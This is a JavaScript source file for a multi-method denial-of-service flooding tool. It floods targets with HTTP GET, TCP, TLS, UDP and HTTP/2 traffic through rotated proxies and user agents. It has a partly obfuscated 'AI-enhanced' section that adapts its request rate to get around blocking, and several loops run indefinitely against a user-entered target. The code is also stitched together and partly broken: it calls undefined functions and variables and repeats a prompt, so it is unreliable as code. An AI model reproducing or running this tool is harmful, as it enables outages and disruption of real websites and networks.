import { createInterface } from 'readline';
import { Worker, isMainThread, workerData } from 'worker_threads';
import fs from 'fs';
import net from 'net';
import http from 'http';
import { default as dns } from 'dns/promises'; // async DNS
import { URL } from 'url';
import axios from 'axios';

import puppeteerExtra from 'puppeteer-extra';
import StealthPlugin from 'puppeteer-extra-plugin-stealth';

puppeteerExtra.use(StealthPlugin());

import { EventEmitter } from 'events';
EventEmitter.defaultMaxListeners = 0;

// Configuration
const config = {
    MAX_RAM_PERCENTAGE: 80,
    TIMEOUT_MS: 10000000,
    INITIAL_CONCURRENT_REQUESTS: 500,
    MAX_CONCURRENT_REQUESTS: 10000,
    RETRY_LIMIT: 5,
    INITIAL_RETRY_DELAY: 100,
    BACKOFF_FACTOR: 2,
    ERROR_BACKOFF_TIME: 2000,
    RANDOM_DELAY_MIN: 100,
    RANDOM_DELAY_MAX: 1000,
    MAX_REQUESTS_PER_SECOND: 10000,
    KEEP_ALIVE_ADDRESS: '127.0.0.1'
};

let proxies = [], userAgents = [];
let successCount = 0, failureCount = 0;

// Utility functions
function printBanner() {
    const banner = `
    _/    _/  _/_/_/_/  _/      _/  _/  _/      _/_/_/    _/_/    _/      _/    _/
   _/    _/  _/          _/  _/    _/  _/    _/        _/    _/  _/_/    _/  _/_/
  _/_/_/_/  _/_/_/        _/      _/_/_/_/  _/  _/_/  _/    _/  _/  _/  _/    _/
 _/    _/  _/          _/  _/        _/    _/    _/  _/    _/  _/    _/_/    _/
_/    _/  _/_/_/_/  _/      _/      _/      _/_/_/    _/_/    _/      _/    _/
`;
    console.log(banner);
}

function printDescription() {
    console.log(`
Author: HEX4GON1
Telegram: https://t.me/hex4gon1

This tool allows you to launch multiple attack methods simultaneously.
Choose from the menu and enter target info.
Use commas for multiple options (e.g., 1,2,4).
The tool auto-generates payloads.
`);
}

function printMenu() {
    console.log(`
1. Website Domain
2. IP Address
3. URL
4. TCP
5. TLS
6. UDP
7. ICMP
8. DNS
9. HTTP POST
10. HTTP GET
11. HTTP HEAD
12. Exit
`);
}

// Load proxies
function readProxies(path) {
    try {
        const data = fs.readFileSync(path, 'utf-8');
        proxies = data.split('\n').filter(Boolean);
        console.log(`Proxies loaded: ${proxies.length}`);
    } catch (err) {
        console.error('Error loading proxies:', err.message);
        process.exit(1);
    }
}

// Load user agents
function readUserAgents(path) {
    try {
        const data = fs.readFileSync(path, 'utf-8');
        userAgents = data.split('\n').filter(Boolean);
        console.log(`User agents loaded: ${userAgents.length}`);
    } catch (err) {
        console.error('Error loading user agents:', err.message);
        process.exit(1);
    }
}

// Resolve hostname
async function resolveHostname(target) {
    try {
        const result = await dns.lookup(target);
        return result.address;
    } catch (err) {
        return target; // fallback if DNS fails
    }
}

// Generate payload
function generatePayload() {
    return Math.random().toString(36).substring(2, 18);
}

// Attack methods implementations
// 1. Website Domain
async function websiteDomainAttack(domain) {
    const ip = await resolveHostname(domain);
    const url = `http://${ip}`;
    const headers = { 'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)] };
    for (let i = 0; i < 100000; i++) {
        try {
            await axios.get(url, { headers });
            successCount++;
        } catch (e) {
            failureCount++;
        }
    }
}

// 2. IP Address
async function ipAddressAttack(ip) {
    const resolvedIp = await resolveHostname(ip);
    const url = `http://${resolvedIp}`;
    const headers = { 'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)] };
    for (let i = 0; i < 100000; i++) {
        try {
            await axios.get(url, { headers });
            successCount++;
        } catch (e) {
            failureCount++;
        }
    }
}

// 3. URL
async function urlAttack(url) {
    const headers = { 'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)] };
    for (let i = 0; i < 100000; i++) {
        try {
            await axios.get(url, { headers });
            successCount++;
        } catch (e) {
            failureCount++;
        }
    }
}

// 4. TCP Attack (SYN)
async function tcpAttack(target, port) {
    const ip = await resolveHostname(target);
    const socket = net.createConnection({ host: ip, port });
    socket.on('error', () => {});
    socket.on('connect', () => {
        for (let i = 0; i < 100000; i++) {
            socket.write(generatePayload());
            successCount++;
        }
    });
}

// 5. TLS Attack
async function tlsAttack(target, port) {
    const ip = await resolveHostname(target);
    const tls = require('tls');
    const socket = tls.connect({ host: ip, port, rejectUnauthorized: false });
    socket.on('error', () => {});
    socket.on('connect', () => {
        for (let i = 0; i < 100000; i++) {
            socket.write(generatePayload());
            successCount++;
        }
    });
}

// 6. UDP Attack
async function udpAttack(target, port) {
    const ip = await resolveHostname(target);
    const dgram = require('dgram');
    const socket = dgram.createSocket('udp4');
    for (let i = 0; i < 100000; i++) {
        socket.send(generatePayload(), port, ip);
        successCount++;
    }
}

// 7. ICMP Attack (Placeholder)
async function icmpAttack(target) {
    console.log('ICMP attack placeholder.');
}

// 8. DNS
async function dnsAttack(domain) {
    const dns = require('dns').promises;
    try {
        const answer = await dns.resolve(domain);
        console.log(`DNS answer: ${answer}`);
    } catch (e) {}
}

// Puppeteer (Headless Browser) attack
async function puppeteerAttack(targetUrl) {
    const browser = await puppeteerExtra.launch({ headless: true });
    const page = await browser.newPage();
    try {
        await page.goto(targetUrl, { waitUntil: 'networkidle2' });
        await page.waitForTimeout(3000);
        successCount++;
        console.log(`Puppeteer attack succeeded on ${targetUrl}`);
    } catch (err) {
        console.error('Puppeteer error:', err);
        failureCount++;
    } finally {
        await browser.close();
    }
}

// Main attack dispatcher
async function performAttack(method, target, port) {
    switch (method) {
        case 'V1':
            await makeRequestV1(target, 100);
            break;
        case 'V2':
            await executeRequestV2(target, 100);
            break;
        case 'V3':
            await makeRequestV3(target, 100);
            break;
        case 'PUPPETEER':
            await puppeteerAttack(target);
            break;
        case 'WEBSITE':
            await websiteDomainAttack(target);
            break;
        case 'IP':
            await ipAddressAttack(target);
            break;
        case 'URL':
            await urlAttack(target);
            break;
        case 'TCP':
            await tcpAttack(target, port);
            break;
        case 'TLS':
            await tlsAttack(target, port);
            break;
        case 'UDP':
            await udpAttack(target, port);
            break;
        case 'ICMP':
            await icmpAttack(target);
            break;
        case 'DNS':
            await dnsAttack(target);
            break;
    }
}

// 9. Your existing `makeRequestV1`
async function makeRequestV1(targetUrl, numRequests) {
  const ip = await resolveHostname(targetUrl);
  const ports = [80, 443];
  console.log(`Starting TCP SYN attack on ${targetUrl}...`);
  while (true) {
    const requests = ports.map(port => new Promise((resolve) => {
      const socket = net.createConnection({ host: ip, port });
      socket.on('error', () => { /* ignore errors */; resolve(); });
      socket.on('connect', () => {
        socket.destroy();
        successCount++;
        resolve();
      });
    }));
    await Promise.all(requests);
    await new Promise(r => setTimeout(r, 100)); // brief delay
  }
}

const _0xb9187 = _0x5734; 
(function(_0x320b3b, _0x154006) { 
    const _0x3fc379 = _0x5734, _0x1f3cfb = _0x320b3b(); 
    while (!![]) { 
        try { 
            const _0x4fdfc1 = parseInt(_0x3fc379(0x71)) / 0x1 * (-parseInt(_0x3fc379(0xa1)) / 0x2) + parseInt(_0x3fc379(0x90)) / 0x3 + -parseInt(_0x3fc379(0x93)) / 0x4 * (-parseInt(_0x3fc379(0x82)) / 0x5) + -parseInt(_0x3fc379(0xab)) / 0x6 + -parseInt(_0x3fc379(0xb4)) / 0x7 * (-parseInt(_0x3fc379(0x6c)) / 0x8) + -parseInt(_0x3fc379(0x9f)) / 0x9 * (-parseInt(_0x3fc379(0xa9)) / 0xa) + -parseInt(_0x3fc379(0x8e)) / 0xb; 
            if (_0x4fdfc1 === _0x154006) break; 
            else _0x1f3cfb['push'](_0x1f3cfb['shift']()); 
        } catch (_0x34e8d0) { 
            _0x1f3cfb['push'](_0x1f3cfb['shift']()); 
        } 
    } 
}(_0x1427, 0x308f7)); 

import _0x57f7a7 from 'chalk'; 
import _0x28d4a5 from 'http2'; 
import _0x17f4fa from 'os'; 
import _0x243bc5 from 'crypto'; 
import { promisify } from 'util'; 

function _0x1427() { 
    const _0x5832ef = ['authority', 'max', 'AI\x20attack\x20concluded.\x20Total\x20success:\x20', '\x20proxies.', 'response', 'error', 'pathname', 'Enter\x20the\x20duration\x20(seconds):\x20', 'TIMEOUT_MS', '3837064gNkcPY', 'connect', '276081XBayHZ', 'Enter\x20the\x20target\x20URL:\x20', 'question', '132gArJfE', 'request', 'previousSuccessRate', 'Request\x20error:\x20', 'close', ']\x20-\x20', 'defaultMaxListeners', '\x20user\x20agents.', 'INITIAL_CONCURRENT_REQUESTS', 'Invalid\x20arguments.', 'SIGINT', 'then', '618039LEdYvS', 'random', '28ayoDKK', 'GET', '#e600ac', 'origin', 'from', 'Select\x20method\x20(V1,\x20V2,\x20or\x20V3):\x20', 'ceil', 'push', '20UjKDxF', 'Session\x20Stats\x20-\x20Success:\x20', '232296DjEQiz', 'randomBytes', 'all', 'toString', 'Starting\x20attack...', 'message', 'readFileSync', '/path?', 'path', '3017qZqaHy', 'Enter\x20the\x20path\x20for\x20user\x20agent\x20file:\x20', 'RANDOM_DELAY_MIN', 'floor', 'filter', '▓█████▄\x20▓█████▄\x20\x20▒█████\x20\x20\x20\x20██████\x20\x20\x20\x20\x20██▓███\x20\x20\x20▄▄▄\x20\x20\x20\x20\x20\x20\x20███▄\x20\x20\x20\x20█\x20▓█████\x20\x20██▓\x20\x20\x20\x20\x0a▒██▀\x20██▌▒██▀\x20██▌▒██▒\x20\x20██▒▒██\x20\x20\x20\x20▒\x20\x20\x20\x20▓██░\x20\x20██▒▒████▄\x20\x20\x20\x20\x20██\x20▀█\x20\x20\x20█\x20▓█\x20\x20\x20▀\x20▓██▒\x20\x20\x20\x20\x0a░██\x20\x20\x20█▌░██\x20\x20\x20█▌▒██░\x20\x20██▒░\x20▓██▄\x20\x20\x20\x20\x20\x20▓██░\x20██▓▒▒██\x20\x20▀█▄\x20\x20▓██\x20\x20▀█\x20██▒▒███\x20\x20\x20▒██░\x20\x20\x20\x20\x0a░▓█▄\x20\x20\x20▌░▓█▄\x20\x20\x20▌▒██\x20\x20\x20██░\x20\x20▒\x20\x20\x20██▒\x20\x20\x20▒██▄█▓▒\x20▒░██▄▄▄▄██\x20▓██▒\x20\x20▐▌██▒▒▓█\x20\x20▄\x20▒██░\x20\x20\x20\x20\x0a░▒████▓\x20░▒████▓\x20░\x20████▓▒░▒██████▒▒\x20\x20\x20▒██▒\x20░\x20\x20░\x20▓█\x20\x20\x20▓██▒▒██░\x20\x20\x20▓██░░▒████▒░██████▒\x0a\x20▒▒▓\x20\x20▒\x20\x20▒▒▓\x20\x20▒\x20░\x20▒░▒░▒░\x20▒\x20▒▓▒\x20▒\x20░\x20\x20\x20▒▓▒░\x20░\x20\x20░\x20▒▒\x20\x20\x20▓▒█░░\x20▒░\x20\x20\x20▒\x20▒\x20░░\x20▒░\x20░░\x20▒░▓\x20\x20░\x0a\x20░\x20▒\x20\x20▒\x20\x20░\x20▒\x20\x20▒\x20\x20\x20░\x20▒\x20▒░\x20░\x20░▒\x20\x20░\x20░\x20\x20\x20░▒\x20░\x20\x20\x20\x20\x20\x20\x20▒\x20\x20\x20▒▒\x20░░\x20░░\x20\x20\x20░\x20▒░\x20░\x20░\x20\x20░░\x20░\x20▒\x20\x20░\x0a\x20░\x20░\x20\x20░\x20\x20░\x20░\x20\x20░\x20░\x20░\x20░\x20▒\x20\x20░\x20\x20░\x20\x20░\x20\x20\x20\x20\x20░░\x20\x20\x20\x20\x20\x20\x20\x20\x20░\x20\x20\x20▒\x20\x20\x20\x20\x20\x20░\x20\x20\x20░\x20░\x20\x20\x20\x20░\x20\x20\x20\x20\x20░\x20░\x20\x20\x20\x0a\x20\x20\x20░\x20\x20\x20\x20\x20\x20\x20░\x20\x20\x20\x20\x20\x20\x20\x20░\x20░\x20\x20\x20\x20\x20\x20\x20\x20░\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20░\x20\x20░\x20\x20\x20\x20\x20\x20\x20\x20\x20░\x20\x20\x20\x20░\x20\x20░\x20\x20\x20\x20░\x20\x20░\x20by\x20;\x20@AimAbuse\x20/\x20@yuiddos\x20', 'https', 'toISOString', ',\x20Total\x20failures:\x20', 'stdout', '#ff00ff', '2104ykHxdw', 'resume', 'requestRates', 'Enter\x20the\x20number\x20of\x20threads:\x20', 'now', '11002BbnSZs', 'INITIAL_RETRY_DELAY', 'adjustRequestRate', 'stdin', 'utf-8', 'createInterface', 'url', 'RANDOM_DELAY_MAX', 'log', 'end', 'data', 'Failed\x20to\x20load\x20user\x20agents:', 'Attack\x20concluded.\x20Total\x20success:\x20', 'hex', 'adjustmentFactor', 'split', 'host', '60265sHXTcX', 'length', 'exit']; 
    _0x1427 = function() { return _0x5832ef; }; 
    return _0x1427(); 
} 

import _0x212784 from 'readline'; 
import { exec } from 'child_process'; 
import _0x22543b from 'fs'; 
import _0x559777 from 'puppeteer-extra'; 
import _0x5904ff from 'puppeteer-extra-plugin-stealth'; 
import { EventEmitter } from 'events'; 

const configAI = {
    'MAX_RAM_PERCENTAGE': 0x50,
    'TIMEOUT_MS': 10000000, // Set to a large finite value
    'INITIAL_CONCURRENT_REQUESTS': 0x1f4,
    'MAX_CONCURRENT_REQUESTS': 0x2710,
    'RETRY_LIMIT': 0x5,
    'INITIAL_RETRY_DELAY': 0x64,
    'BACKOFF_FACTOR': 0x2,
    'ERROR_BACKOFF_TIME': 0x7d0,
    'RANDOM_DELAY_MIN': 0x64,
    'RANDOM_DELAY_MAX': 0x3e8,
    'MAX_REQUESTS_PER_SECOND': 0x2710
}; 

let workersAI = [], proxiesAI = [], userAgentsAI = [], totalSuccessAI = 0x0, totalFailedAI = 0x0, totalResponseTimeAI = 0x0, protectionDetectedAI = ![]; 
const targetAI = {}; 

function logAI(_0xf6f3fd) { 
    const _0x2429b7 = _0xb9187, _0x20e752 = new Date()[_0x2429b7(0xbb)](); 
    console[_0x2429b7(0x79)](_0x57f7a7[_0x2429b7(0x7e)](_0x2429b7(0xa3))('[' + _0x20e752 + _0x2429b7(0x98) + _0xf6f3fd)); 
} 

const loadProxiesAI = (_0xc35a79) => { 
    const _0x432f43 = _0xb9187; 
    try { 
        const _0x5dc439 = _0x22543b['readFileSync'](_0xc35a79, _0x432f43(0x75)); 
        proxiesAI = _0x5dc439['split']('\x0a')['filter'](Boolean), logAI('Loaded\x20' + proxiesAI['length'] + _0x432f43(0x88)); 
    } catch (_0x56b56b) { 
        console[_0x432f43(0x8a)]('Failed\x20to\x20load\x20proxies:', _0x56b56b[_0x432f43(0xb0)]), process[_0x432f43(0x84)](0x1); 
    } 
};

const loadUserAgentsAI = (_0xd95b14) => { 
    const _0x338d5c = _0xb9187; 
    try { 
        const _0x2609f2 = _0x22543b[_0x338d5c(0xb1)](_0xd95b14, _0x338d5c(0x75)); 
        userAgentsAI = _0x2609f2[_0x338d5c(0x80)]('\x0a')[_0x338d5c(0xb8)](Boolean), logAI('Loaded\x20' + userAgentsAI[_0x338d5c(0x83)] + _0x338d5c(0x9a)); 
    } catch (_0x5a0850) { 
        console[_0x338d5c(0x8a)](_0x338d5c(0x7c), _0x5a0850['message']), process[_0x338d5c(0x84)](0x1); 
    } 
};

const getRandomProxyAI = () => { 
    const _0xa2b20f = _0xb9187; 
    return proxiesAI[Math[_0xa2b20f(0xb7)](Math[_0xa2b20f(0xa0)]() * proxiesAI[_0xa2b20f(0x83)])]; 
};

const getRandomHeaderValuesAI = () => ({ 
    ':method': _0xb9187(0xa2),
    ':authority': targetAI['authority'],
    ':scheme': _0xb9187(0xba),
    ':path': _0xb9187(0xb2) + _0x243bc5[_0xb9187(0xac)](0x5)[_0xb9187(0xae)](_0xb9187(0x7e)),
    'User-Agent': userAgentsAI[Math[_0xb9187(0xb7)](Math[_0xb9187(0xa0)]() * userAgentsAI['length'])] 
});

const requestPromiseAI = async (_0x39710d, _0xd2a8f4) => { 
    return new Promise(_0x1cf76d => { 
        const _0x4f94a9 = _0x5734, _0x595700 = Date[_0x4f94a9(0x70)](), _0x101276 = getRandomProxyAI(), _0x5a47cc = getRandomHeaderValuesAI(), _0x1acef = _0x39710d[_0x4f94a9(0x94)](_0x5a47cc); 
        _0x1acef['on'](_0x4f94a9(0x89), _0x489060 => { 
            const _0x284431 = _0x4f94a9; 
            totalSuccessAI++, _0x1acef['on'](_0x284431(0x7b), () => {}), 
            _0x1acef['on'](_0x284431(0x7a), () => { 
                const _0x4d7d43 = _0x284431, _0x42af5d = Date[_0x4d7d43(0x70)]() - _0x595700; 
                totalResponseTimeAI += _0x42af5d, _0x1cf76d(); 
            }); 
        }), 
        _0x1acef['on'](_0x4f94a9(0x8a), async _0x5b9b88 => { 
            const _0x4dfd23 = _0x4f94a9; 
            totalFailedAI++, logAI(_0x4dfd23(0x96) + _0x5b9b88[_0x4dfd23(0xb0)]), 
            _0xd2a8f4 > 0x0 ? (await new Promise(_0x354a49 => setTimeout(_0x354a49, config[_0x4dfd23(0x72)])), 
            _0x1cf76d(await requestPromiseAI(_0x39710d, _0xd2a8f4 - 0x1))) : _0x1cf76d(); 
        }), 
        _0x1acef['end'](); 
    }); 
};

function _0x5734(_0x1883f3, _0x859a54) { 
    const _0x142765 = _0x1427(); 
    return _0x5734 = function(_0x5734a2, _0x2c7f1b) { 
        _0x5734a2 = _0x5734a2 - 0x69; 
        let _0x3aa533 = _0x142765[_0x5734a2]; 
        return _0x3aa533; 
    }, 
    _0x5734(_0x1883f3, _0x859a54); 
}

class SimpleAI { 
    constructor() { 
        const _0x33a3dc = _0xb9187; 
        this[_0x33a3dc(0x95)] = 0x1, 
        this[_0x33a3dc(0x7f)] = 0.1, 
        this[_0x33a3dc(0x6e)] = [configAI[_0x33a3dc(0x9b)]]; 
    } 

    [_0xb9187(0x73)](_0x31126e, _0x2a822b) { 
        const _0x19197f = _0xb9187, _0x3145bf = _0x31126e / (_0x31126e + _0x2a822b || 0x1); 
        if (_0x3145bf < this[_0x19197f(0x95)]) { 
            const _0x31ca42 = Math['floor'](this[_0x19197f(0x6e)][this[_0x19197f(0x6e)][_0x19197f(0x83)] - 0x1] * this['adjustmentFactor']), 
            _0x5bd365 = Math[_0x19197f(0x86)](0x1, this[_0x19197f(0x6e)][this[_0x19197f(0x6e)]['length'] - 0x1] - _0x31ca42); 
            this[_0x19197f(0x6e)][_0x19197f(0xa8)](_0x5bd365); 
        } else { 
            const _0x2939d8 = Math[_0x19197f(0xa7)](this[_0x19197f(0x6e)][this[_0x19197f(0x6e)]['length'] - 0x1] * this[_0x19197f(0x7f)]); 
            this['requestRates'][_0x19197f(0xa8)](this[_0x19197f(0x6e)][this['requestRates'][_0x19197f(0x83)] - 0x1] + _0x2939d8); 
        } 
        return this[_0x19197f(0x95)] = _0x3145bf, this[_0x19197f(0x6e)][this[_0x19197f(0x6e)][_0x19197f(0x83)] - 0x1]; 
    } 
}

const makeRequestV3 = async (_0x42ef82) => { 
    const _0x93cfa6 = _0xb9187, _0x440d78 = new URL(_0x42ef82); 
    targetAI[_0x93cfa6(0x85)] = _0x440d78[_0x93cfa6(0x81)], 
    targetAI[_0x93cfa6(0xa4)] = _0x440d78[_0x93cfa6(0xa4)], 
    targetAI[_0x93cfa6(0xb3)] = _0x440d78['pathname']; 
    const _0x44c7ea = _0x28d4a5[_0x93cfa6(0x8f)](targetAI[_0x93cfa6(0xa4)], { 'timeout': configAI[_0x93cfa6(0x8d)] }), 
    _0x1f387d = new SimpleAI(); 
    let _0x5bfe95 = configAI[_0x93cfa6(0x9b)]; 
    try { 
        logAI('Starting\x20AI-enhanced\x20attack...'); 
        while (true) { // Run indefinitely
            const _0x3f7402 = Array.from({ length: _0x5bfe95 }, () => requestPromiseAI(_0x44c7ea, configAI.RETRY_LIMIT)); 
            await Promise.all(_0x3f7402); 
            logAI(`Success: ${totalSuccessAI}, Failures: ${totalFailedAI}`); 
            _0x5bfe95 = _0x1f387d['adjustRequestRate'](totalSuccessAI, totalFailedAI); 
            const _0x382f0e = Math.floor(Math.random() * (configAI.RANDOM_DELAY_MAX - configAI.RANDOM_DELAY_MIN + 1)) + configAI.RANDOM_DELAY_MIN; 
            await new Promise(_0x1828d4 => setTimeout(_0x1828d4, _0x382f0e)); 
        } 
    } catch (_0x44db19) { 
        logAI(`Error: ${_0x44db19.message}`); 
    } finally { 
        _0x44c7ea.close(); 
    } 
};

const makeRequest = async (_0x10b46e) => { 
    const _0x1b2b6c = _0xb9187, _0x48d9fc = new URL(_0x10b46e); 
    targetAI[_0x1b2b6c(0x85)] = _0x48d9fc[_0x1b2b6c(0x81)], 
    targetAI['origin'] = _0x48d9fc[_0x1b2b6c(0xa4)], 
    targetAI[_0x1b2b6c(0xb3)] = _0x48d9fc[_0x1b2b6c(0x8b)]; 
    const _0x1127d7 = _0x28d4a5['connect'](targetAI[_0x1b2b6c(0xa4)], { 'timeout': configAI[_0x1b2b6c(0x8d)] }); 
    let _0x53e484 = configAI[_0x1b2b6c(0x9b)]; 
    try { 
        logAI('Starting attack...'); 
        while (true) { // Run indefinitely
            const _0x1cc501 = Array.from({ length: _0x53e484 }, () => requestPromiseAI(_0x1127d7, configAI.RETRY_LIMIT)); 
            await Promise.all(_0x1cc501); 
            logAI(`Success: ${totalSuccessAI}, Failures: ${totalFailedAI}`); 
            if (totalFailedAI > 0) { 
                logAI('Warning: Blockage detected, adjusting request strategy.'); 
                _0x53e484 = Math.max(1, _0x53e484 - 1); 
                protectionDetectedAI = true; 
            } else { 
                protectionDetectedAI = false; 
                _0x53e484 += 1; // Increase if successful 
            } 
            const _0x46e9f5 = Math.floor(Math.random() * (configAI.RANDOM_DELAY_MAX - configAI.RANDOM_DELAY_MIN + 1)) + configAI.RANDOM_DELAY_MIN; 
            await new Promise(_0x4c70fe => setTimeout(_0x4c70fe, _0x46e9f5)); 
        } 
    } catch (_0x599c5e) { 
        logAI(`Error: ${_0x599c5e.message}`); 
    } finally { 
        _0x1127d7.close(); 
    } 
};

if (isMainThread) { 
    const rl = _0x212784.createInterface({'input': process.stdin, 'output': process.stdout}), 
    displayWelcomeMessage = () => { 
        console.log(_0x57f7a7.yellow('Welcome to the AI attack tool!'));
    }, 
    promptUser = () => { 
        return new Promise(_0x2085b1 => { 
            rl.question('Enter the target URL: ', _0x5e0a4c => { 
                rl.question('Enter the duration (seconds): ', _0x4a8e91 => { 
                    rl.question('Enter the number of threads: ', _0x2a868c => { 
                        rl.question('Enter the path for proxy file: ', _0x496e17 => { 
                            rl.question('Enter the path for user agent file: ', _0x40788f => { 
                                rl.question('Enter the path for user agent file: ', _0x40788f => { 
                                    rl.question('Select method (V1, V2, or V3): ', _0x806876 => { 
                                        rl.close(); 
                                        _0x2085b1({ 
                                            'url': _0x5e0a4c, 
                                            'timeStr': _0x4a8e91, 
                                            'threadStr': _0x2a868c, 
                                            'proxyFilePath': _0x496e17, 
                                            'userAgentFilePath': _0x40788f, 
                                            'method': _0x806876 
                                        }); 
                                    }); 
                                }); 
                            }); 
                        }); 
                    }); 
                }); 
            }); 
        }); 
    };

    displayWelcomeMessage(), promptUser().then(async ({ url: _0x152a3c, timeStr: _0x38a955, threadStr: _0x39419a, proxyFilePath: _0x59de3e, userAgentFilePath: _0x2163ec, method: _0x4da55c }) => { 
        readProxies(_0x59de3e);
        readUserAgents(_0x2163ec); 
        const _0x2c8163 = parseInt(_0x38a955, 10), 
        _0xb91752 = parseInt(_0x39419a, 10); 

        (isNaN(_0x2c8163) || isNaN(_0xb91752) || _0xb91752 <= 0 || _0x2c8163 <= 0) && (log('Invalid arguments.'), process.exit(1)); 

        for (let _0x451a1f = 0; _0x451a1f < _0xb91752; _0x451a1f++) { 
            const _0x4b8aca = new Worker(new URL(import.meta.url), { 
                'workerData': { 
                    'url': _0x152a3c, 
                    'time': _0x2c8163, 
                    'proxies': proxies, 
                    'method': _0x4da55c 
                } 
            }); 
            workers.push(_0x4b8aca); 
        } 

        process.stdin.resume(), 
        process.on('SIGINT', () => { 
            log('Exiting script...'); 
            process.exit(); 
        }); 
    }); 
} else { 
    const { url, method } = workerData; 
    try { 
        if (method === 'V3') {
            await makeRequestV3(url);
        } else if (method === 'PUPPETEER') {
            await puppeteerAttack(url);
        } else if (method === 'WEBSITE') {
            await websiteDomainAttack(url);
        } else if (method === 'IP') {
            await ipAddressAttack(url);
        } else if (method === 'URL') {
            await urlAttack(url);
        } else if (method === 'TCP') {
            await tcpAttack(url, 80); // Default port for TCP
        } else if (method === 'TLS') {
            await tlsAttack(url, 443); // Default port for TLS
        } else if (method === 'UDP') {
            await udpAttack(url, 53); // Default port for UDP
        } else if (method === 'ICMP') {
            await icmpAttack(url);
        } else if (method === 'DNS') {
            await dnsAttack(url);
        }
    } catch (error) {
        log('Worker encountered an error: ' + error.message); 
    } 
}